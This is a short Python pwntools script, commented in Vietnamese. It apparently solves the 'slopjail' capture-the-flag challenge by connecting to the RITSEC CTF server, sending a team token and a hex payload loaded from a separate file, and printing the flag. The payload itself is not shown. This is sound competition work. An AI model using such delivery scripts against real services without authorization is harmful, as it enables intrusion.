from pwn import *
# context.log_level = 'debug'

# Cấu hình thông tin server
host = 'slopjail.ctf.ritsec.club'
port = 1900
team_token = "YOUR_TEAM_TOKEN_HERE"

# Đọc file payload hex đã tạo từ bước trước
with open("payload.txt", "r") as f:
    payload = f.read().strip()

# Kết nối
r = remote(host, port)

# 1. Xử lý phần nhập Token của giải
r.recvuntil(b"Enter your CTFd team token:")
r.sendline(team_token.encode())

# 2. Đợi script jail.py khởi động và yêu cầu slop
# Thường nó sẽ in ra "slopjail is ai..." rồi đến "gimme slop: "
r.recvuntil(b"gimme slop: ")

print("[+] Đang gửi slop (hơi nặng, đợi tí nhé)...")
r.sendline(payload.encode())

# 3. Nhận kết quả (Flag)
# Script jail.py sẽ in: "thought for X s: <nội dung flag>"
print("[+] Kết quả từ server:")
print(r.recvall().decode())